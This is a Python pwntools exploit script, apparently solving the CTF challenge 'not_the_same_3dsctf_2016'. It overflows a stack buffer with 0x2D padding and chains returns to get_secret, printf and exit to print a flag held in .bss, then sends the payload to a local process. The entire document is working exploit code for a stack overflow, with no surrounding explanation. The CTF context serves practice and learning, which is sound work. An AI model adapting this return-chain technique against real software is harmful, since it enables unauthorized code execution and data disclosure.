from pwn import *
context(log_level = 'debug')
file_ = r"E:\ctf\CTF2\PWN\not_the_same_3dsctf_2016\d5288a1ad6a1d3fb49a4612cdfb0d8ee8cfc2c54bfe0d7a4589806425742638d"

elf = ELF(file_)
# get_secret	.text	080489A0	0000003F	0000001C		R	.	.	.	.	.	.	T	.	.
get_secret = elf.symbols["get_secret"]
# print(hex(get_secret))

printf = elf.symbols["printf"]

# exit	.text	0804E660	00000015	0000000C	00000004	.	.	.	.	.	.	.	T	.	.
exit_ = elf.symbols["exit"]

'''
    .bss:080ECA2D                 public fl4g
    .bss:080ECA2D fl4g            db    ? ;               ; DATA XREF: get_secret+26↑o
'''

fl4g = 0x080ECA2D

q = process(file_)

payload = flat(b'a' * 0x2D, p32(get_secret), p32(printf), p32(exit_), p32(fl4g))

q.sendline(payload)
q.interactive()